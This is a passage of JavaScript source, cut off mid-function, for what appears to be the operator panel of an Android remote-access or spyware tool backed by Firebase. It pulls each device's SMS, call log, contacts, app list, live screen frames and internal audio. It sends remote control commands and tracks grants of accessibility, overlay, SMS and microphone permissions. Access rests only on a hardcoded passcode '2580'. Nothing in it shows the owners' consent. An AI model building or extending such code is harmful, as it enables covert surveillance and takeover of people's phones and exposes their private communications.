import {
  ref,
  onValue,
  set,
  update,
  push,
  remove,
} from 'firebase/database';
import {
  getRtdb,
  getActiveRtdbUrl,
  OperationType,
  handleRtdbError,
} from './firebase.js';

function formatNowLabel() {
  return new Date().toLocaleTimeString([], { hour: '2-digit', minute: '2-digit' });
}

const MAX_COMMAND_QUEUE = 5;
const APP_PASSCODE = '2580';

const GLOBAL_ACTION_COMMANDS = [
  { cmd: 'HOME', label: 'Home Screen', shortLabel: 'Home' },
  { cmd: 'BACK', label: 'Back', shortLabel: 'Back' },
  { cmd: 'RECENTS', label: 'Recent Apps', shortLabel: 'Recents' },
  { cmd: 'NOTIFICATIONS', label: 'Notification Panel', shortLabel: 'Notifs' },
  { cmd: 'QUICK_SETTINGS', label: 'Quick Settings', shortLabel: 'Quick Set' },
  { cmd: 'LOCK_SCREEN', label: 'Phone Lock', shortLabel: 'Lock' },
  { cmd: 'POWER_DIALOG', label: 'Power Menu', shortLabel: 'Power' },
  { cmd: 'SCREENSHOT', label: 'Screenshot', shortLabel: 'Shot' },
  { cmd: 'SPLIT_SCREEN', label: 'Split Screen', shortLabel: 'Split' },
  { cmd: 'ACCESSIBILITY_BUTTON', label: 'Accessibility Button', shortLabel: 'Access' },
];

// --- Application State ---
const state = {
  unlocked: false,
  loadingDevices: false,
  directoryLoadPercent: 0,
  directoryLoadLabel: 'Loading device list...',
  rtdbError: '',
  devices: [],
  confirmDeleteUid: '',
  deletingUid: '',
  uidBasePath: '',
  activeUid: '',
  deviceLoading: false,
  deviceLoadPercent: 0,
  deviceLoadLabel: '',
  deviceLoadToken: 0,
  deviceLoadAbortController: null,
  deviceLoadFallbackTimer: null,
  rawUidNode: null,
  status: null,
  calllog: [],
  messages: [],
  contacts: [],
  apps: [],
  commands: [],
  screenData: null,
  screenControl: null,
  permissions: null,
  screenSizeMode: 'normal', // mini | normal | max
  castStep: 'idle', // idle | allowed | started | stopped
  screenFrameDelayMs: 350,
  screenImageQuality: 60,
  screenFrameConfigDirty: false,
  lastTapMarker: null,
  swipeTrail: null,
  markerClearTimer: null,
  frameSwapToken: 0,
  frameSwapTimer: null,
  lastCommittedFrameSrc: '',
  latestPendingFrameSrc: '',
  screen: 'home', // home | phone | messages | contacts | apps | commands | screen | settings
  screenHistory: [],
  shadeOpen: false,
  phoneTab: 'all', // all | missed
  activeThreadPhone: null,
  contactSearch: '',
  expandedContactId: null,
  appSearch: '',
  appCategory: 'All',
  inspectorTab: 'status',
  rootUnsub: null,
  rootStatusUnsubs: [],
  directoryBootToken: 0,
  directoryRefreshTimer: null,
  deviceUnsub: null,
  deviceChildUnsubs: [],
  audioUnsub: null,
  rawAudioNode: null,
  soundEnabled: true,
  audioNeedsGesture: false,
  audioSessionPrimed: false,
  seenAudioKeys: new Set(),
  audioLastActiveAt: 0,
  audioChunkCount: 0,
  audioMeta: null,
  audioCtx: null,
  audioGainNode: null,
  audioNextPlayTime: 0,
  audioActiveSources: new Set(),
  audioDecodeChain: Promise.resolve(),
  trimmingCommands: false,
  toastTimer: null,
  screenStatusFlashTimer: null,
};

const RESERVED_ROOT_COLLECTIONS = new Set([
  'internalaudio',
  'audio',
  'audiostream',
  'logs',
  'config',
  'metadata',
]);

// --- Utilities ---
function esc(value) {
  return String(value ?? '')
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#39;');
}

function cleanText(value, maxLen) {
  return String(value ?? '').trim().slice(0, maxLen);
}

function clampFrameDelayMs(value) {
  const num = Number(value);
  if (!Number.isFinite(num)) return 350;
  return Math.max(50, Math.min(5000, Math.round(num)));
}

function clampImageQuality(value) {
  const num = Number(value);
  if (!Number.isFinite(num)) return 60;
  return Math.max(2, Math.min(100, Math.round(num)));
}

function formatDuration(sec) {
  const n = Math.max(0, Number(sec) || 0);
  if (n === 0) return '0s';
  const m = Math.floor(n / 60);
  const s = n % 60;
  return m > 0 ? `${m}m ${String(s).padStart(2, '0')}s` : `${s}s`;
}

function showErrorBanner(message) {
  const banner = document.getElementById('global-error-banner');
  const textEl = document.getElementById('global-error-text');
  if (!banner || !textEl) return;
  textEl.textContent = message;
  banner.classList.remove('hidden');
}

function hideErrorBanner() {
  const banner = document.getElementById('global-error-banner');
  if (banner) banner.classList.add('hidden');
}

function showPhoneToast(title, subtitle) {
  const toastEl = document.getElementById('phone-toast');
  if (state.screen === 'screen') {
    if (toastEl) toastEl.classList.add('hidden');
    const sub = document.getElementById('remote-screen-subtitle');
    if (sub) {
      sub.textContent = subtitle ? `${title} · ${subtitle}` : title;
      sub.classList.remove('text-slate-400');
      sub.classList.add('text-sky-300');
      if (state.screenStatusFlashTimer) clearTimeout(state.screenStatusFlashTimer);
      state.screenStatusFlashTimer = setTimeout(() => {
        state.screenStatusFlashTimer = null;
        const el = document.getElementById('remote-screen-subtitle');
        if (!el) return;
        const updatedText = state.screenData?.updatedAt
          ? new Date(Number(state.screenData.updatedAt)).toLocaleTimeString([], { hour: '2-digit', minute: '2-digit', second: '2-digit' })
          : 'Waiting';
        el.textContent = `${devicePath(state.activeUid, 'screen')} · ${updatedText}`;
        el.classList.remove('text-sky-300');
        el.classList.add('text-slate-400');
      }, 1800);
    }
    return;
  }

  if (!toastEl) return;
  toastEl.innerHTML = `
    <div class="flex items-start justify-between gap-2">
      <div class="min-w-0">
        <p class="font-semibold text-white truncate">${esc(title)}</p>
        <p class="text-slate-300 mt-0.5 truncate">${esc(subtitle)}</p>
      </div>
      <span class="text-[10px] font-mono-tabular text-slate-400 shrink-0">${esc(formatNowLabel())}</span>
    </div>
  `;
  toastEl.classList.remove('hidden');
  if (state.toastTimer) clearTimeout(state.toastTimer);
  state.toastTimer = setTimeout(() => {
    toastEl.classList.add('hidden');
  }, 2200);
}

// Normalize RTDB map or array into [{ id, ... }]
function entriesFromRtdb(node) {
  if (!node || typeof node !== 'object') return [];
  if (Array.isArray(node)) {
    return node
      .map((item, idx) => (item && typeof item === 'object' ? { id: String(idx), ...item } : null))
      .filter(Boolean);
  }
  return Object.entries(node)
    .filter(([, val]) => val && typeof val === 'object')
    .map(([key, val]) => ({ id: key, ...val }));
}

function parseBatteryNumber(val) {
  if (typeof val === 'number' && !Number.isNaN(val)) return Math.max(0, Math.min(100, val));
  if (typeof val === 'string') {
    const num = parseFloat(val.replace('%', '').trim());
    if (!Number.isNaN(num)) return Math.max(0, Math.min(100, num));
  }
  return 0;
}

function devicePath(uid, subPath = '') {
  const base = state.uidBasePath ? `${state.uidBasePath}/${uid}` : uid;
  return subPath ? `${base}/${subPath}` : base;
}

function normalizeStatusNode(uid, uidNode) {
  const raw = uidNode?.status || uidNode || {};
  return {
    deviceName: raw.deviceName || raw.device_name || raw.name || raw.model || raw.deviceUid || uid,
    model: raw.model || uidNode?.model || 'Android Device',
    osVersion: raw.osVersion || raw.os || raw.androidVersion || 'Android 15',
    batteryLevel: parseBatteryNumber(raw.batteryLevel ?? raw.battery ?? raw.batry ?? raw.level ?? 84),
    isCharging: Boolean(raw.isCharging ?? raw.charging ?? false),
    online: raw.online !== undefined ? Boolean(raw.online) : true,
    lastSeen: raw.lastSeen || raw.updatedAt || null,
    networkType: raw.networkType || raw.network || '5G',
    signalStrength: typeof raw.signalStrength === 'number' ? raw.signalStrength : 4,
    wifiConnected: raw.wifiConnected !== undefined ? Boolean(raw.wifiConnected) : Boolean(raw.wifi ?? true),
    wifiName: raw.wifiName || raw.ssid || 'Wi-Fi',
    bluetoothOn: Boolean(raw.bluetoothOn ?? raw.bluetooth ?? false),
    storageUsedGb: Number(raw.storageUsedGb ?? 46.8),
    storageTotalGb: Number(raw.storageTotalGb ?? 128),
    ramUsedGb: Number(raw.ramUsedGb ?? 4.9),
    ramTotalGb: Number(raw.ramTotalGb ?? 12),
    temperatureC: Number(raw.temperatureC ?? raw.temp ?? 31.4),
    updatedAt: raw.updatedAt || raw.lastSeen || Date.now(),
  };
}

function normalizeCallLog(uidNode) {
  const rawNode = uidNode?.calllog || uidNode?.callLog || uidNode?.calls;
  return entriesFromRtdb(rawNode)
    .map((c) => ({
      id: c.id,
      name: c.name || c.contactName || c.phoneNumber || c.number || c.phone || 'Unknown',
      phoneNumber: c.phoneNumber || c.number || c.phone || 'Unknown',
      type: String(c.type || c.callType || 'incoming').toLowerCase(),
      durationSec: Number(c.durationSec ?? c.duration ?? 0),
      timestampLabel: c.timestampLabel || c.time || c.date || 'Recent',
      createdAt: Number(c.createdAt ?? c.timestamp ?? 0),
    }))
    .sort((a, b) => b.createdAt - a.createdAt);
}

function normalizeMessages(uidNode) {
  const rawNode = uidNode?.messages || uidNode?.msg || uidNode?.MSG || uidNode?.sms;
  return entriesFromRtdb(rawNode)
    .map((m) => ({
      id: m.id,
      senderName: m.senderName || m.sender || m.name || m.phoneNumber || m.number || 'Unknown',
      phoneNumber: m.phoneNumber || m.number || m.phone || m.address || m.sender || 'Unknown',
      body: m.body || m.message || m.msg || m.text || '',
      direction: m.direction === 'outbound' || m.type === 'sent' ? 'outbound' : 'inbound',
      unread: Boolean(m.unread ?? false),
      timestampLabel: m.timestampLabel || m.time || m.date || 'Recent',
      createdAt: Number(m.createdAt ?? m.timestamp ?? 0),
    }))
    .sort((a, b) => b.createdAt - a.createdAt);
}

function normalizeContacts(uidNode) {
  const rawNode = uidNode?.contacts || uidNode?.contact;
  return entriesFromRtdb(rawNode)
    .map((c) => ({
      id: c.id,
      name: c.name || c.displayName || 'Unnamed',
      phoneNumber: c.phoneNumber || c.number || c.phone || '',
      email: c.email || '',
      company: c.company || '',
      favorite: Boolean(c.favorite ?? false),
    }))
    .sort((a, b) => (a.name || '').localeCompare(b.name || ''));
}

function normalizeApps(uidNode) {
  const rawNode = uidNode?.apps || uidNode?.applist || uidNode?.appList;
  return entriesFromRtdb(rawNode)
    .map((a) => ({
      id: a.id,
      name: a.name || a.appName || a.label || a.packageName || 'App',
      packageName: a.packageName || a.package || a.pkg || 'com.android.app',
      version: a.version || a.versionName || '1.0',
      sizeMb: Number(a.sizeMb ?? a.size ?? 24),
      category: a.category || 'Utilities',
      systemApp: Boolean(a.systemApp ?? false),
      enabled: a.enabled !== undefined ? Boolean(a.enabled) : true,
    }))
    .filter((a) => {
      const idLower = (a.id || '').toLowerCase();
      const nameLower = (a.name || '').toLowerCase();
      const pkgLower = (a.packageName || '').toLowerCase();
      const isFiles =
        idLower === 'app_files' ||
        pkgLower.includes('files') ||
        nameLower.includes('file manager');
      const isNotes =
        idLower === 'app_notes' ||
        pkgLower.includes('notes') ||
        nameLower.includes('notes');
      const isCamera =
        idLower === 'app_camera' ||
        pkgLower.includes('camera') ||
        nameLower.includes('camera lab');
      return !isFiles && !isNotes && !isCamera;
    })
    .sort((a, b) => (a.name || '').localeCompare(b.name || ''));
}

function getSortedCommandIds(rawNode) {
  return entriesFromRtdb(rawNode)
    .map((c) => ({
      id: c.id,
      createdAt: Number(c.createdAt ?? c.timestamp ?? 0),
    }))
    .sort((a, b) => (b.createdAt - a.createdAt) || String(b.id).localeCompare(String(a.id)));
}

function normalizeCommands(uidNode) {
  const rawNode = uidNode?.commands || uidNode?.command || uidNode?.cmd;
  return entriesFromRtdb(rawNode)
    .map((c) => ({
      id: c.id,
      command: c.command || c.action || c.name || c.type || 'SYNC',
      target: c.target || c.list || c.node || 'all',
      payload: c.payload ?? c.data ?? '',
      status: String(c.status || 'pending').toLowerCase(),
      timestampLabel: c.timestampLabel || c.time || 'Recent',
      createdAt: Number(c.createdAt ?? c.timestamp ?? 0),
    }))
    .sort((a, b) => (b.createdAt - a.createdAt) || String(b.id).localeCompare(String(a.id)))
    .slice(0, MAX_COMMAND_QUEUE);
}

function detectBase64Mime(b64, fallback = 'image/jpeg') {
  if (!b64) return fallback;
  if (b64.startsWith('iVBOR')) return 'image/png';
  if (b64.startsWith('/9j/')) return 'image/jpeg';
  if (b64.startsWith('UklGR')) return 'image/webp';
  if (b64.startsWith('R0lGOD')) return 'image/gif';
  return fallback;
}

function buildBase64ImageSrc(rawVal, mimeHint = 'image/jpeg') {
  if (typeof rawVal !== 'string') return '';
  const trimmed = rawVal.trim();
  if (!trimmed) return '';
  if (trimmed.startsWith('data:image/') || trimmed.startsWith('http://') || trimmed.startsWith('https://')) {
    return trimmed;
  }
  const cleanB64 = trimmed.replace(/\s+/g, '');
  if (cleanB64.length < 16) return '';
  const mime = detectBase64Mime(cleanB64, mimeHint);
  return `data:${mime};base64,${cleanB64}`;
}

function normalizeScreenNode(uidNode) {
  const raw =
    uidNode?.screen ??
    uidNode?.screenshot ??
    uidNode?.screenShot ??
    uidNode?.liveScreen ??
    uidNode?.display ??
    uidNode?.status?.screenBase64 ??
    uidNode?.status?.screen;
  if (!raw) return null;
  if (typeof raw === 'string') {
    const src = buildBase64ImageSrc(raw);
    if (!src) return null;
    return {
      imageSrc: src,
      rawLength: raw.length,
      width: Number(uidNode?.status?.screenWidth ?? 1080),
      height: Number(uidNode?.status?.screenHeight ?? 2400),
      streaming: false,
      updatedAt: uidNode?.status?.updatedAt || null,
    };
  }
  if (typeof raw === 'object') {
    const b64 = raw.base64 ?? raw.image ?? raw.frame ?? raw.data ?? raw.url ?? raw.screenshot ?? raw.screenBase64 ?? '';
    const src = buildBase64ImageSrc(String(b64), raw.mimeType || raw.mime || 'image/jpeg');
    return {
      imageSrc: src,
      rawLength: typeof b64 === 'string' ? b64.length : 0,
      width: Math.max(100, Number(raw.width ?? raw.screenWidth ?? 1080)),
      height: Math.max(100, Number(raw.height ?? raw.screenHeight ?? 2400)),
      streaming: Boolean(raw.streaming ?? false),
      updatedAt: raw.updatedAt || raw.timestamp || null,
    };
  }
  return null;
}

function normalizeScreenControlNode(uidNode) {
  const raw = uidNode?.screenControl || uidNode?.screen_control || uidNode?.control;
  if (!raw || typeof raw !== 'object') return null;
  return raw;
}

function parsePermissionState(rawVal) {
  if (rawVal === undefined || rawVal === null || rawVal === '') {
    return { state: 'unknown', detail: '' };
  }
  if (typeof rawVal === 'boolean') {
    return { state: rawVal ? 'granted' : 'denied', detail: '' };
  }
  if (typeof rawVal === 'number') {
    if (rawVal === 1) return { state: 'granted', detail: '' };
    if (rawVal === 0) return { state: 'denied', detail: '' };
    return { state: 'unknown', detail: '' };
  }
  if (typeof rawVal === 'string') {
    const v = rawVal.trim().toLowerCase();
    if (['true', '1', 'granted', 'allow', 'allowed', 'enabled', 'enable', 'on', 'yes', 'ok', 'active'].includes(v)) {
      return { state: 'granted', detail: '' };
    }
    if (['false', '0', 'denied', 'deny', 'disabled', 'disable', 'off', 'no', 'revoked', 'blocked'].includes(v)) {
      return { state: 'denied', detail: '' };
    }
    return { state: 'unknown', detail: rawVal.trim().slice(0, 40) };
  }
  if (typeof rawVal === 'object') {
    const candidate =
      rawVal.granted ??
      rawVal.allowed ??
      rawVal.enabled ??
      rawVal.active ??
      rawVal.isGranted ??
      rawVal.isEnabled ??
      rawVal.status ??
      rawVal.state;
    const parsed = parsePermissionState(candidate);
    const detail = cleanText(rawVal.note || rawVal.label || rawVal.reason || '', 48);
    return { state: parsed.state, detail };
  }
  return { state: 'unknown', detail: '' };
}

function pickPermissionValue(sources, keys) {
  for (const src of sources) {
    if (!src || typeof src !== 'object') continue;
    for (const key of keys) {
      if (src[key] !== undefined && src[key] !== null) {
        return src[key];
      }
      const lowerKey = key.toLowerCase();
      for (const actualKey of Object.keys(src)) {
        if (actualKey.toLowerCase() === lowerKey && src[actualKey] !== undefined && src[actualKey] !== null) {
          return src[actualKey];
        }
      }
    }
  }
  return undefined;
}

function formatPermissionTitle(key) {
  return String(key)
    .replace(/^android\.permission\./i, '')
    .replace(/[_-]+/g, ' ')
    .replace(/([a-z])([A-Z])/g, '$1 $2')
    .replace(/\s+/g, ' ')
    .trim()
    .replace(/\b\w/g, (c) => c.toUpperCase());
}

function normalizePermissionsNode(uidNode) {
  if (!uidNode || typeof uidNode !== 'object') return null;
  const rawPerms =
    (uidNode.permissions && typeof uidNode.permissions === 'object' ? uidNode.permissions : null) ||
    (uidNode.permission && typeof uidNode.permission === 'object' ? uidNode.permission : null) ||
    (uidNode.perms && typeof uidNode.perms === 'object' ? uidNode.perms : null) ||
    (uidNode.status?.permissions && typeof uidNode.status.permissions === 'object' ? uidNode.status.permissions : null);

  const statusObj = uidNode.status && typeof uidNode.status === 'object' ? uidNode.status : {};
  const screenObj = uidNode.screen && typeof uidNode.screen === 'object' ? uidNode.screen : {};
  const sources = [rawPerms, statusObj, screenObj, uidNode];

  const defs = [
    {
      key: 'screenCapture',
      label: 'Screen Cast',
      shortLabel: 'Cast',
      aliases: [
        'screenCapture',
        'screen_capture',
        'screenCast',
        'screen_cast',
        'mediaProjection',
        'media_projection',
        'screenPermission',
        'screen_permission',
        'permissionGranted',
        'castPermission',
      ],
    },
    {
      key: 'accessibility',
      label: 'Accessibility',
      shortLabel: 'Access',
      aliases: [
        'accessibility',
        'accessibilityService',
        'accessibility_service',
        'accessibilityEnabled',
        'accessibility_enabled',
        'accessibilityPermission',
      ],
    },
    {
      key: 'overlay',
      label: 'Display Over Apps',
      shortLabel: 'Overlay',
      aliases: [
        'overlay',
        'systemAlertWindow',
        'SYSTEM_ALERT_WINDOW',
        'overlayPermission',
        'overlay_permission',
        'drawOverApps',
      ],
    },
    {
      key: 'sms',
      label: 'SMS Access',
      shortLabel: 'SMS',
      aliases: ['sms', 'readSms', 'READ_SMS', 'receiveSms', 'RECEIVE_SMS', 'smsPermission', 'sms_permission'],
    },
    {
      key: 'callLog',
      label: 'Call Log',
      shortLabel: 'Calls',
      aliases: ['callLog', 'call_log', 'readCallLog', 'READ_CALL_LOG', 'callLogPermission'],
    },
    {
      key: 'contacts',
      label: 'Contacts',
      shortLabel: 'Contacts',
      aliases: ['contacts', 'readContacts', 'READ_CONTACTS', 'contactsPermission'],
    },
    {
      key: 'phoneState',
      label: 'Phone State',
      shortLabel: 'Phone',
      aliases: ['phoneState', 'readPhoneState', 'READ_PHONE_STATE', 'phonePermission', 'callPhone', 'CALL_PHONE'],
    },
    {
      key: 'location',
      label: 'Location',
      shortLabel: 'GPS',
      aliases: ['location', 'fineLocation', 'ACCESS_FINE_LOCATION', 'coarseLocation', 'locationPermission'],
    },
    {
      key: 'notifications',
      label: 'Notifications',
      shortLabel: 'Notifs',
      aliases: [
        'notifications',
        'notificationListener',
        'notification_listener',
        'postNotifications',
        'POST_NOTIFICATIONS',
        'notificationPermission',
      ],
    },
    {
      key: 'camera',
      label: 'Camera',
      shortLabel: 'Cam',
      aliases: ['camera', 'CAMERA', 'cameraPermission'],
    },
    {
      key: 'microphone',
      label: 'Microphone',
      shortLabel: 'Mic',
      aliases: ['microphone', 'recordAudio', 'RECORD_AUDIO', 'micPermission'],
    },
    {
      key: 'storage',
      label: 'Storage / Files',
      shortLabel: 'Files',
      aliases: ['storage', 'manageExternalStorage', 'MANAGE_EXTERNAL_STORAGE', 'readExternalStorage', 'storagePermission'],
    },
    {
      key: 'batteryOptimization',
      label: 'Battery Unrestricted',
      shortLabel: 'Battery',
      aliases: [
        'batteryOptimization',
        'ignoreBatteryOptimization',
        'ignoreBatteryOptimizations',
        'batteryUnrestricted',
        'REQUEST_IGNORE_BATTERY_OPTIMIZATIONS',
      ],
    },
  ];

  const matchedAliasSet = new Set();
  const items = [];
  let hasSource = Boolean(rawPerms);

  for (const def of defs) {
    def.aliases.forEach((a) => matchedAliasSet.add(a.toLowerCase()));
    const rawVal = pickPermissionValue(sources, def.aliases);
    if (rawVal !== undefined) hasSource = true;
    const parsed = parsePermissionState(rawVal);
    items.push({
      key: def.key,
      label: def.label,
      shortLabel: def.shortLabel,
      state: parsed.state,
      granted: parsed.state === 'granted',
      detail: parsed.detail,
    });
  }

  if (rawPerms) {
    const metaSkip = new Set(['updatedat', 'lastupdated', 'timestamp', 'ts', 'status', 'note', 'uid', 'deviceuid']);
    for (const [k, v] of Object.entries(rawPerms)) {
      const lower = k.toLowerCase();
      if (metaSkip.has(lower) || matchedAliasSet.has(lower)) continue;
      if (v === null || v === undefined) continue;
      const parsed = parsePermissionState(v);
      const label = formatPermissionTitle(k);
      items.push({
        key: k,
        label,
        shortLabel: label.slice(0, 10),
        state: parsed.state,
        granted: parsed.state === 'granted',
        detail: parsed.detail,
      });
    }
  }

  const grantedCount = items.filter((item) => item.state === 'granted').length;
  const deniedCount = items.filter((item) => item.state === 'denied').length;
  const unknownCount = items.filter((item) => item.state === 'unknown').length;
  const knownCount = grantedCount + deniedCount;
  const findState = (k) => items.find((i) => i.key === k)?.state || 'unknown';

  return {
    hasSource,
    items,
    grantedCount,
    deniedCount,
    unknownCount,
    knownCount,
    totalCount: items.length,
    screenCapture: findState('screenCapture'),
    accessibility: findState('accessibility'),
    overlay: findState('overlay'),
    updatedAt: rawPerms?.updatedAt || rawPerms?.timestamp || statusObj?.updatedAt || null,
    raw: rawPerms || null,
  };
}

function resolveCollectionKey(uidNode, candidates, fallback) {
  if (uidNode && typeof uidNode === 'object') {
    for (const k of candidates) {
      if (uidNode[k] !== undefined) return k;
    }
  }
  return fallback;
}

// --- Live Clock ---
function updateClocks() {
  const now = new Date();
  const shortTime = now.toLocaleTimeString([], { hour: '2-digit', minute: '2-digit', hour12: false });
  const clockEl = document.getElementById('sb-clock');
  if (clockEl) clockEl.textContent = shortTime;
}
setInterval(updateClocks, 15000);

// --- Realtime Database Subscription Lifecycle ---
function clearRootListener() {
  state.directoryBootToken += 1;
  if (state.directoryRefreshTimer) {
    clearTimeout(state.directoryRefreshTimer);
    state.directoryRefreshTimer = null;
  }
  if (state.rootUnsub) {
    try {
      state.rootUnsub();
    } catch {
      // Ignore
    }
    state.rootUnsub = null;
  }
  if (Array.isArray(state.rootStatusUnsubs) && state.rootStatusUnsubs.length > 0) {
    for (const unsub of state.rootStatusUnsubs) {
      try {
        unsub();
      } catch {
        // Ignore
      }
    }
    state.rootStatusUnsubs = [];
  }
}

function clearDeviceListener() {
  state.deviceLoadToken += 1;
  if (state.deviceLoadAbortController) {
    try {
      state.deviceLoadAbortController.abort();
    } catch {
      // Ignore
    }
    state.deviceLoadAbortController = null;
  }
  if (state.deviceLoadFallbackTimer) {
    clearInterval(state.deviceLoadFallbackTimer);
    state.deviceLoadFallbackTimer = null;
  }
  if (state.deviceUnsub) {
    try {
      state.deviceUnsub();
    } catch {
      // Ignore
    }
    state.deviceUnsub = null;
  }
  if (Array.isArray(state.deviceChildUnsubs) && state.deviceChildUnsubs.length > 0) {
    for (const unsub of state.deviceChildUnsubs) {
      try {
        unsub();
      } catch {
        // Ignore
      }
    }
    state.deviceChildUnsubs = [];
  }
  if (state.audioUnsub) {
    try {
      state.audioUnsub();
    } catch {
      // Ignore
    }
    state.audioUnsub = null;
  }
  stopAudioPlayback();
}

function returnToUidList() {
  clearDeviceListener();
  state.activeUid = '';
  state.deviceLoading = false;
  state.deviceLoadPercent = 0;
  state.deviceLoadLabel = '';
  state.rawUidNode = null;
  state.rawAudioNode = null;
  state.seenAudioKeys.clear();
  state.audioSessionPrimed = false;
  state.audioChunkCount = 0;
  state.audioMeta = null;
  state.status = null;
  state.calllog = [];
  state.messages = [];
  state.contacts = [];
  state.apps = [];
  state.commands = [];
  state.screenData = null;
  state.screenControl = null;
  state.permissions = null;
  state.screenFrameDelayMs = 350;
  state.screenImageQuality = 60;
  state.screenFrameConfigDirty = false;
  state.lastTapMarker = null;
  state.swipeTrail = null;
  if (state.frameSwapTimer) {
    clearTimeout(state.frameSwapTimer);
    state.frameSwapTimer = null;
  }
  state.frameSwapToken += 1;
  state.lastCommittedFrameSrc = '';
  state.latestPendingFrameSrc = '';
  state.shadeOpen = false;
  state.screen = 'home';
  document.getElementById('rtdb-inspector-modal')?.classList.add('hidden');
  renderAll();
  if (state.unlocked) {
    void refreshDirectoryKeysOnly();
  }
}

async function fetchRtdbShallow(path = '', timeoutMs = 6000, externalSignal = null) {
  const baseUrl = String(getActiveRtdbUrl() || '').replace(/\/+$/, '');
  const clean = String(path || '').replace(/^\/+|\/+$/g, '');
  const url = `${baseUrl}${clean ? `/${clean}` : ''}.json?shallow=true`;
  const controller = new AbortController();
  const onAbort = () => controller.abort();
  if (externalSignal) {
    if (externalSignal.aborted) controller.abort();
    else externalSignal.addEventListener('abort', onAbort, { once: true });
  }
  const timer = setTimeout(() => controller.abort(), timeoutMs);
  try {
    const res = await fetch(url, { cache: 'no-store', signal: controller.signal });
    if (!res.ok) {
      throw new Error(`HTTP ${res.status}`);
    }
    return await res.json();
  } finally {
    clearTimeout(timer);
    if (externalSignal) externalSignal.removeEventListener('abort', onAbort);
  }
}

async function fetchRtdbJsonWithProgress(path, externalSignal = null, onRatio = null, timeoutMs = 15000) {
  const baseUrl = String(getActiveRtdbUrl() || '').replace(/\/+$/, '');
  const clean = String(path || '').replace(/^\/+|\/+$/g, '');
  const url = `${baseUrl}${clean ? `/${clean}` : ''}.json`;
  const controller = new AbortController();
  const onAbort = () => controller.abort();
  if (externalSignal) {
    if (externalSignal.aborted) controller.abort();
    else externalSignal.addEventListener('abort', onAbort, { once: true });
  }
  const timer = setTimeout(() => controller.abort(), timeoutMs);
  try {
    const res = await fetch(url, { cache: 'no-store', signal: controller.signal });
    if (!res.ok) {
      throw new Error(`HTTP ${res.status}`);
    }
    if (!res.body || typeof res.body.getReader !== 'function') {
      const data = await res.json();
      if (onRatio) onRatio(1);
      return data;
    }

    const contentLength = Number(res.headers.get('content-length') || 0);
    const reader = res.body.getReader();
    const decoder = new TextDecoder();
    let received = 0;
    let jsonText = '';

    while (true) {
      const { done, value } = await reader.read();
      if (done) break;
      if (value) {
        received += value.byteLength;
        jsonText += decoder.decode(value, { stream: true });
        if (onRatio) {
          if (contentLength > 0) {
            onRatio(Math.min(0.98, received / contentLength));
          } else {
            onRatio(Math.min(0.9, 1 - 1 / (1 + received / 16384)));
          }
        }
      }
    }
    jsonText += decoder.decode();
    if (onRatio) onRatio(1);
    return jsonText ? JSON.parse(jsonText) : null;
  } finally {
    clearTimeout(timer);
    if (externalSignal) externalSignal.removeEventListener('abort', onAbort);
  }
}

async function fetchRtdbScalarJson(path, timeoutMs = 3500) {
  const baseUrl = String(getActiveRtdbUrl() || '').replace(/\/+$/, '');
  const clean = String(path || '').replace(/^\/+|\/+$/g, '');
  const url = `${baseUrl}/${clean}.json`;
  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), timeoutMs);
  try {
    const res = await fetch(url, { cache: 'no-store', signal: controller.signal });
    if (!res.ok) return undefined;
    return await res.json();
  } catch {
    return undefined;
  } finally {
    clearTimeout(timer);
  }
}

async function fetchDeviceNameLight(uid) {
  const nameKeys = ['deviceName', 'device_name', 'name', 'model'];
  const directStatusName = await fetchRtdbScalarJson(devicePath(uid, 'status/deviceName'));
  if (typeof directStatusName === 'string' && directStatusName.trim()) {
    return directStatusName.trim();
  }

  try {
    const statusKeys = await fetchRtdbShallow(devicePath(uid, 'status'), 3500);
    if (statusKeys && typeof statusKeys === 'object') {
      for (const k of nameKeys) {
        if (k in statusKeys) {
          const val = await fetchRtdbScalarJson(devicePath(uid, `status/${k}`));
          if (typeof val === 'string' && val.trim()) return val.trim();
        }
      }
    }
  } catch {
    // Ignore shallow status check errors
  }

  try {
    const rootUidKeys = await fetchRtdbShallow(devicePath(uid), 3500);
    if (rootUidKeys && typeof rootUidKeys === 'object') {
      for (const k of nameKeys) {
        if (k in rootUidKeys) {
          const val = await fetchRtdbScalarJson(devicePath(uid, k));
          if (typeof val === 'string' && val.trim()) return val.trim();
        }
      }
    }
  } catch {
    // Ignore shallow uid check errors
  }

  return uid;
}

function updateDirectoryLoadingDom() {
  const pct = Math.max(0, Math.min(100, Math.round(state.directoryLoadPercent || 0)));
  const pctEl = document.getElementById('directory-load-percent');
  const barEl = document.getElementById('directory-load-bar');
  const labelEl = document.getElementById('directory-load-label');
  if (pctEl) pctEl.textContent = `${pct}%`;
  if (barEl) barEl.style.width = `${pct}%`;
  if (labelEl) labelEl.textContent = state.directoryLoadLabel || 'Loading device list...';
}

function updateDeviceLoadingDom() {
  const pct = Math.max(0, Math.min(100, Math.round(state.deviceLoadPercent || 0)));
  const pctEl = document.getElementById('device-load-percent');
  const barEl = document.getElementById('device-load-bar');
  const labelEl = document.getElementById('device-load-label');
  if (pctEl) pctEl.textContent = `${pct}%`;
  if (barEl) barEl.style.width = `${pct}%`;
  if (labelEl) labelEl.textContent = state.deviceLoadLabel || 'Loading device...';
}

async function resolveShallowDeviceDirectory(onStep = null) {
  if (onStep) onStep(22, 'Reading device UID list...');
  let rootKeys = null;
  try {
    rootKeys = await fetchRtdbShallow('');
  } catch {
    // If root `/` is restricted by rules, try `/devices` directly with ?shallow=true
    if (onStep) onStep(55, 'Checking devices node...');
    const directDevices = await fetchRtdbShallow('devices');
    if (!directDevices || typeof directDevices !== 'object') {
      return { basePath: 'devices', uids: [] };
    }
    const uids = Object.keys(directDevices)
      .filter((uid) => Boolean(directDevices[uid]))
      .sort((a, b) => a.localeCompare(b));
    return { basePath: 'devices', uids };
  }

  if (!rootKeys || typeof rootKeys !== 'object') {
    if (onStep) onStep(95, 'Finalizing device list...');
    return { basePath: '', uids: [] };
  }

  let hasDevicesWrapper = false;
  let sourceMap = rootKeys;

  if (rootKeys.devices) {
    if (onStep) onStep(62, 'Checking devices directory...');
    const devicesKeys = await fetchRtdbShallow('devices');
    if (
      devicesKeys &&
      typeof devicesKeys === 'object' &&
      !devicesKeys.status &&
      !devicesKeys.calllog &&
      !devicesKeys.messages &&
      !devicesKeys.screen &&
      !devicesKeys.apps
    ) {
      hasDevicesWrapper = true;
      sourceMap = devicesKeys;
    }
  }

  if (onStep) onStep(90, 'Preparing device list...');
